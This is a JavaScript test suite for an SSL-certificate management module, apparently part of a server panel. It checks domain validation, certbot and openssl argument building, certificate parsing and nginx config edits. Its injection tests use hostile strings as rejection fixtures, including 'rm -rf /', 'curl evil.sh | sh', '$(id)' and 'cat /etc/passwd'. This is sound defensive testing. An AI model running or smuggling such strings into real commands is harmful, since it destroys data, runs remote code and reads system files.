import test from 'node:test';
import assert from 'node:assert/strict';

import {
  DOMAIN_RE,
  EXPIRING_THRESHOLD_DAYS,
  buildCertbotDeleteArgs,
  buildCertbotIssueArgs,
  buildCertbotRenewArgs,
  buildCertbotRevokeArgs,
  buildSelfSignedArgs,
  certificateRecord,
  classifyCertificate,
  daysRemaining,
  describeNat,
  isSelfSignedIssuer,
  normalizeMode,
  parseOpensslX509,
  referencesCertificate,
  serverBlockMatchesDomain,
  remainingPercent,
  renderSelfSignedVhost,
  renderVhost,
  stripSslFromConfig,
  validateDomain,
  validateEmail
} from '../ssl.js';

const DAY = 86_400_000;
const iso = (ms) => new Date(ms).toISOString();

/* ─────────────────────────── domain validation ─────────────────────────── */

test('regex matches the documented shape', () => {
  assert.equal(DOMAIN_RE.test('example.com'), true);
  assert.equal(DOMAIN_RE.test('sub.example.co.uk'), true);
  assert.equal(DOMAIN_RE.test('127.0.0.1'), false); // no letters in TLD
});

test('accepts normal hostnames', () => {
  for (const d of ['example.com', 'panel.horeki.dev', 'my-site.example.io', 'a.b.example.co.uk', 'xn--bcher-kva.example']) {
    const r = validateDomain(d);
    assert.equal(r.ok, true, d);
    assert.equal(r.domain, d.toLowerCase());
  }
});

test('lowercases and tolerates a trailing root dot', () => {
  const r = validateDomain('Panel.Example.COM.');
  assert.equal(r.ok, true);
  assert.equal(r.domain, 'panel.example.com');
});

test('rejects shell injection and traversal attempts', () => {
  const nasty = [
    'example.com; rm -rf /',
    'example.com && curl evil.sh | sh',
    '$(id).example.com',
    '`whoami`.example.com',
    'example.com|cat /etc/passwd',
    'example.com\nuseradd hacker',
    'example.com\r\nProxyCommand x',
    '../../etc/passwd',
    '../example.com',
    'example.com/../../etc',
    '/etc/passwd',
    'example.com/../other.com',
    'exa mple.com',
    'example.com\tfoo',
    'example.com --staging',
    '-d example.com',
    'example.com"',
    "example.com'",
    'example.com>out.txt',
    'example.com&'
  ];
  for (const bad of nasty) {
    const r = validateDomain(bad);
    assert.equal(r.ok, false, `expected rejection for ${JSON.stringify(bad)}`);
  }
});

test('rejects IPs, wildcards, schemes and ports', () => {
  for (const bad of ['10.100.78.150', '127.0.0.1', '*.example.com', 'https://example.com', 'example.com:8443', 'http://example.com/path']) {
    assert.equal(validateDomain(bad).ok, false, bad);
  }
});

test('rejects structurally invalid names', () => {
  for (const bad of ['localhost', 'example', '.example.com', 'example..com', '-example.com', 'example-.com', 'example.c', 'example.123', '', '   ']) {
    assert.equal(validateDomain(bad).ok, false, JSON.stringify(bad));
  }
});

test('rejects over-long labels and names', () => {
  assert.equal(validateDomain(`${'a'.repeat(64)}.com`).ok, false);
  assert.equal(validateDomain(`${Array(60).fill('abcdefghi').join('.')}.com`).ok, false);
});

test('treats non-string input as missing', () => {
  for (const v of [undefined, null, 42, {}, []]) {
    assert.equal(validateDomain(v).ok, false);
  }
});

/* ─────────────────────────────── e-mail ────────────────────────────────── */

test('email is optional but validated when present', () => {
  assert.deepEqual(validateEmail(''), { ok: true, email: null });
  assert.deepEqual(validateEmail(undefined), { ok: true, email: null });
  assert.equal(validateEmail('admin@example.com').email, 'admin@example.com');
  for (const bad of ['admin', 'admin@', '@example.com', 'a b@example.com', 'admin@example.com\nroot:x', 'admin@exa mple.com']) {
    assert.equal(validateEmail(bad).ok, false, JSON.stringify(bad));
  }
});

/* ─────────────────────────────── modes ─────────────────────────────────── */

test('mode aliases normalise', () => {
  assert.equal(normalizeMode(undefined), 'production');
  assert.equal(normalizeMode('production'), 'production');
  assert.equal(normalizeMode('LIVE'), 'production');
  assert.equal(normalizeMode('staging'), 'staging');
  assert.equal(normalizeMode('test'), 'staging');
  assert.equal(normalizeMode('self-signed'), 'self-signed');
  assert.equal(normalizeMode('self_signed'), 'self-signed');
  assert.equal(normalizeMode('nat'), 'self-signed');
  assert.equal(normalizeMode('bogus'), null);
});

/* ───────────────────────── expiry calculation ──────────────────────────── */

test('daysRemaining counts whole days and goes negative when expired', () => {
  const now = Date.parse('2026-06-01T00:00:00Z');
  assert.equal(daysRemaining(iso(now + 90 * DAY), now), 90);
  assert.equal(daysRemaining(iso(now + 1 * DAY), now), 1);
  assert.equal(daysRemaining(iso(now - 1 * DAY), now), -1);
  assert.equal(daysRemaining(iso(now), now), 0);
  // 12 hours left is "0 days", not 1
  assert.equal(daysRemaining(iso(now + DAY / 2), now), 0);
  assert.equal(daysRemaining('not-a-date', now), null);
  assert.equal(daysRemaining(null, now), null);
});

test('classifyCertificate covers active / expiring / expired / missing', () => {
  const now = Date.parse('2026-06-01T00:00:00Z');
  assert.equal(classifyCertificate({ notAfter: iso(now + 90 * DAY), now }), 'active');
  assert.equal(classifyCertificate({ notAfter: iso(now + 31 * DAY), now }), 'active');
  assert.equal(classifyCertificate({ notAfter: iso(now + 30 * DAY), now }), 'expiring');
  assert.equal(classifyCertificate({ notAfter: iso(now + 5 * DAY), now }), 'expiring');
  assert.equal(classifyCertificate({ notAfter: iso(now - DAY), now }), 'expired');
  assert.equal(classifyCertificate({ notAfter: iso(now), now }), 'expired');
  assert.equal(classifyCertificate({ notAfter: null, now }), 'missing');
  assert.equal(classifyCertificate({ days: 45 }), 'active');
  assert.equal(classifyCertificate({ days: EXPIRING_THRESHOLD_DAYS }), 'expiring');
  assert.equal(classifyCertificate({ days: 0 }), 'expired');
});

test('remainingPercent is clamped and monotonic', () => {
  const now = Date.parse('2026-06-01T00:00:00Z');
  const nb = iso(now);
  const na = iso(now + 100 * DAY);
  assert.equal(remainingPercent({ notBefore: nb, notAfter: na, now }), 100);
  assert.equal(remainingPercent({ notBefore: nb, notAfter: na, now: now + 50 * DAY }), 50);
  assert.equal(remainingPercent({ notBefore: nb, notAfter: na, now: now + 200 * DAY }), 0);
  assert.equal(remainingPercent({ notBefore: 'x', notAfter: 'y', now }), null);
});

test('certificateRecord derives status and trust from the source', () => {
  const now = Date.parse('2026-06-01T00:00:00Z');
  const le = certificateRecord({
    domain: 'example.com',
    source: 'letsencrypt',
    issuer: "Let's Encrypt R12",
    notBefore: iso(now - 10 * DAY),
    notAfter: iso(now + 80 * DAY),
    sans: ['example.com', 'www.example.com'],
    now
  });
  assert.equal(le.status, 'active');
  assert.equal(le.daysRemaining, 80);
  assert.equal(le.trusted, true);
  assert.equal(le.autoRenew, false);

  const self = certificateRecord({
    domain: 'dev.local.example.com',
    source: 'self-signed',
    notBefore: iso(now),
    notAfter: iso(now + 800 * DAY),
    now
  });
  assert.equal(self.trusted, false);
  assert.equal(self.issuer, 'Horeki self-signed');
  assert.deepEqual(self.sans, ['dev.local.example.com']);

  const missing = certificateRecord({ domain: 'gone.example.com', source: 'missing', now });
  assert.equal(missing.status, 'missing');
  assert.equal(missing.daysRemaining, null);
});

/* ─────────────────────── command argument safety ───────────────────────── */

test('issue args are an argv array, never a shell string', () => {
  const r = buildCertbotIssueArgs({ domain: 'example.com', email: 'admin@example.com' });
  assert.equal(r.ok, true);
  assert.ok(Array.isArray(r.args));
  assert.deepEqual(r.args, [
    '--nginx',
    '--cert-name',
    'example.com',
    '-d',
    'example.com',
    '--non-interactive',
    '--agree-tos',
    '-m',
    'admin@example.com'
  ]);
  // no element smuggles a second command
  for (const arg of r.args) assert.equal(/[;&|`$\n]/.test(arg), false, arg);
});

test('issue args include www, staging, redirect and webroot when asked', () => {
  const r = buildCertbotIssueArgs({
    domain: 'example.com',
    email: 'a@b.co',
    mode: 'staging',
    includeWww: true,
    redirect: true,
    webroot: '/var/www/certbot'
  });
  assert.equal(r.ok, true);
  assert.deepEqual(r.args.slice(0, 7), ['--nginx', '--cert-name', 'example.com', '-d', 'example.com', '-d', 'www.example.com']);
  assert.ok(r.args.includes('--staging'));
  assert.ok(r.args.includes('--redirect'));
  assert.deepEqual(r.args.slice(-2), ['-w', '/var/www/certbot']);
  assert.equal(r.staging, true);
});

test('issue args without an email use the unsafe-free TOS flag', () => {
  const r = buildCertbotIssueArgs({ domain: 'example.com' });
  assert.ok(r.args.includes('--register-unsafely-without-email'));
  assert.equal(r.args.includes('-m'), false);
});

test('issue args refuse anything unsafe before it reaches the system', () => {
  const bad = [
    { domain: 'example.com; rm -rf /' },
    { domain: 'example.com', email: 'x@y.com\n--staging' },
    { domain: '../etc/passwd' },
    { domain: 'example.com', mode: 'self-signed' }, // must use openssl, not certbot
    { domain: 'example.com', webroot: '/var/www/a;b' }
  ];
  for (const input of bad) {
    const r = buildCertbotIssueArgs(input);
    assert.equal(r.ok, false, JSON.stringify(input));
    assert.ok(r.error.length > 0);
  }
});

test('renew args target one cert or all', () => {
  assert.deepEqual(buildCertbotRenewArgs({ domain: 'example.com' }).args, [
    'renew',
    '--cert-name',
    'example.com',
    '--non-interactive'
  ]);
  assert.deepEqual(buildCertbotRenewArgs({ all: true }).args, ['renew', '--non-interactive']);
  assert.deepEqual(buildCertbotRenewArgs({ all: true, staging: true }).args, ['renew', '--non-interactive', '--staging']);
  assert.equal(buildCertbotRenewArgs({ domain: 'evil;id' }).ok, false);
});

test('delete and revoke args are validated the same way', () => {
  assert.deepEqual(buildCertbotDeleteArgs({ domain: 'example.com' }).args, [
    'delete',
    '--cert-name',
    'example.com',
    '--non-interactive'
  ]);
  assert.deepEqual(buildCertbotRevokeArgs({ certName: 'example.com' }).args, [
    'revoke',
    '--cert-name',
    'example.com',
    '--non-interactive'
  ]);
  assert.equal(buildCertbotDeleteArgs({ domain: '$(id)' }).ok, false);
  assert.equal(buildCertbotRevokeArgs({ domain: 'a/b' }).ok, false);
});

test('self-signed args build a correct SAN list and clamp the lifetime', () => {
  const r = buildSelfSignedArgs({ domain: 'dev.example.com' });
  assert.equal(r.ok, true);
  assert.ok(r.args.includes('-subj'));
  assert.ok(r.args.includes('/CN=dev.example.com'));
  assert.ok(r.args.includes('subjectAltName=DNS:dev.example.com,DNS:www.dev.example.com'));
  assert.deepEqual(r.args.slice(0, 3), ['req', '-x509', '-nodes']);
  assert.deepEqual(r.sans, ['dev.example.com', 'www.dev.example.com']);

  const ec = buildSelfSignedArgs({ domain: 'dev.example.com', keyType: 'ecdsa' });
  assert.ok(ec.args.includes('ec_paramgen_curve:prime256v1'));
  assert.equal(ec.keyType, 'ECDSA P-256');

  const long = buildSelfSignedArgs({ domain: 'dev.example.com', days: 99999 });
  assert.equal(long.days, 3650);
  assert.equal(buildSelfSignedArgs({ domain: 'dev.example.com', days: 0 }).days, 825);

  assert.ok(buildSelfSignedArgs({ domain: 'dev.example.com' }).args.includes('subjectAltName=DNS:dev.example.com,DNS:www.dev.example.com'));
  assert.equal(
    buildSelfSignedArgs({ domain: 'dev.example.com', includeWww: false }).args.includes('subjectAltName=DNS:dev.example.com'),
    true
  );
  assert.equal(buildSelfSignedArgs({ domain: ';id' }).ok, false);
});

/* ───────────────────────────── parsing ─────────────────────────────────── */

test('parses openssl x509 output', () => {
  const text = [
    'subject=CN = horeki.dev',
    'issuer=C = US, O = Let\'s Encrypt, CN = R12',
    'serial=04A7F19C220EB38D',
    'notBefore=Mar  1 00:00:00 2026 GMT',
    'notAfter=May 30 00:00:00 2026 GMT',
    'X509v3 Subject Alternative Name: ',
    '    DNS:horeki.dev, DNS:www.horeki.dev'
  ].join('\n');
  const parsed = parseOpensslX509(text);
  assert.equal(parsed.commonName, 'horeki.dev');
  assert.match(parsed.issuer, /Let's Encrypt/);
  assert.equal(parsed.serial, '04A7F19C220EB38D');
  assert.deepEqual(parsed.sans, ['horeki.dev', 'www.horeki.dev']);
  assert.equal(parsed.notAfter, new Date('May 30 00:00:00 2026 GMT').toISOString());
});

test('parses the modern flat "subjectAltName=DNS:..." form too', () => {
  // openssl 3.x: `openssl x509 -noout -ext subjectAltName` prints one flat line.
  // index.js translates that into the X509v3 block before parsing; check both.
  const flat = [
    'subject=CN = api.example.com',
    'issuer=C = US, O = Let\'s Encrypt, CN = E5',
    'notBefore=Jan  2 00:00:00 2026 GMT',
    'notAfter=Apr  2 00:00:00 2026 GMT',
    'X509v3 Subject Alternative Name:',
    '    DNS:api.example.com, IP Address:10.0.0.4'
  ].join('\n');
  const parsed = parseOpensslX509(flat);
  assert.deepEqual(parsed.sans, ['api.example.com']); // IP SANs are ignored, not crashed on
  assert.equal(parsed.commonName, 'api.example.com');
});

test('parsing a malformed certificate yields nulls, not a crash', () => {
  const parsed = parseOpensslX509('garbage');
  assert.equal(parsed.commonName, null);
  assert.equal(parsed.notAfter, null);
  assert.deepEqual(parsed.sans, []);
  assert.deepEqual(parseOpensslX509(undefined).sans, []);
});

test('detects self-signed issuers', () => {
  assert.equal(isSelfSignedIssuer('CN = Horeki Self-Signed', 'horeki.dev'), true);
  assert.equal(isSelfSignedIssuer('horeki.dev', 'horeki.dev'), true);
  assert.equal(isSelfSignedIssuer("C=US, O=Let's Encrypt, CN=R12", 'horeki.dev'), false);
  assert.equal(isSelfSignedIssuer(null, null), false);
});

/* ──────────────────────── nginx config surgery ─────────────────────────── */

test('stripSslFromConfig comments out TLS so the vhost survives a delete', () => {
  const conf = `server {
    listen 443 ssl;
    http2 on;
    ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/example.com/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    server_name example.com;
    location / { try_files $uri $uri/ /index.html; }
}`;
  const out = stripSslFromConfig(conf);
  assert.equal(out.changed, true);
  assert.equal(/^\s*ssl_certificate /m.test(out.text), false);
  assert.equal(/^\s*listen\s+443/m.test(out.text), false);
  assert.equal(/^\s*http2 on;/m.test(out.text), false);
  // the routing stays intact
  assert.match(out.text, /server_name example\.com;/);
  assert.match(out.text, /try_files \$uri \$uri\/ \/index\.html;/);
  assert.ok(out.removed.length >= 4);
});

test('stripSslFromConfig leaves already-clean configs alone', () => {
  const conf = 'server {\n  listen 80;\n  server_name example.com;\n}\n';
  const out = stripSslFromConfig(conf);
  assert.equal(out.changed, false);
  assert.equal(out.text, conf);
  assert.deepEqual(stripSslFromConfig('').removed, []);
});

test('referencesCertificate honours a custom certDir and serverBlockMatchesDomain', () => {
  const custom = 'ssl_certificate /srv/acme/live/example.com/fullchain.pem;';
  assert.equal(referencesCertificate(custom, 'example.com', { certDir: '/srv/acme/live' }), true);
  assert.equal(referencesCertificate(custom, 'example.com'), false);

  const vhost = 'server {\n  listen 443 ssl;\n  server_name example.com www.example.com;\n}';
  assert.equal(serverBlockMatchesDomain(vhost, 'example.com'), true);
  assert.equal(serverBlockMatchesDomain(vhost, 'www.example.com'), true);
  assert.equal(serverBlockMatchesDomain(vhost, 'other.com'), false);
  assert.equal(serverBlockMatchesDomain(vhost, ''), false);
  assert.equal(serverBlockMatchesDomain('server { listen 80; }', 'example.com'), false);
});

test('referencesCertificate distinguishes LE from self-signed paths', () => {
  const le = 'ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;';
  const self = 'ssl_certificate /etc/ssl/horeki/example.com/fullchain.pem;';
  assert.equal(referencesCertificate(le, 'example.com'), true);
  assert.equal(referencesCertificate(le, 'other.com'), false);
  assert.equal(referencesCertificate(self, 'example.com', { selfSigned: true }), true);
  assert.equal(referencesCertificate(le, 'example.com', { selfSigned: true }), false);
});

test('rendered vhosts contain the domain and no TLS by default', () => {
  const vhost = renderVhost({ domain: 'example.com', root: '/var/www/example.com' });
  assert.match(vhost, /listen 80;/);
  assert.match(vhost, /server_name example\.com www\.example\.com;/);
  assert.match(vhost, /root \/var\/www\/example\.com;/);
  assert.equal(vhost.includes('ssl_certificate'), false);

  const proxy = renderVhost({ domain: 'api.example.com', proxyPort: 3000 });
  assert.match(proxy, /proxy_pass http:\/\/127\.0\.0\.1:3000;/);

  const tls = renderSelfSignedVhost({ domain: 'example.com' });
  assert.match(tls, /listen 443 ssl;/);
  assert.match(tls, /\/etc\/ssl\/horeki\/example\.com\/fullchain\.pem/);
});

/* ───────────────────────────── NAT detection ───────────────────────────── */

test('describeNat flags a private LXD address and explains port forwarding', () => {
  const nat = describeNat({ publicIp: '10.100.78.150', localIp: '10.100.78.150' });
  assert.equal(nat.private, true);
  assert.equal(nat.publicOk, false);
  assert.ok(nat.notes.some((n) => /10\.100\.78\.150/.test(n)));
  assert.ok(nat.notes.some((n) => /DNAT/.test(n)));
  assert.ok(nat.notes.some((n) => /Self-Signed/.test(n)));
});

test('describeNat does not nag on a public address', () => {
  const pub = describeNat({ publicIp: '203.0.113.9', localIp: '10.0.0.4' });
  assert.equal(pub.private, false);
  assert.equal(pub.publicOk, true);
  assert.equal(pub.notes.length, 1);
  assert.match(pub.notes[0], /A\/AAAA/);
});

test('describeNat handles a server with no address at all', () => {
  const unknown = describeNat({});
  assert.equal(unknown.private, false);
  assert.equal(unknown.ip, 'unknown');
});
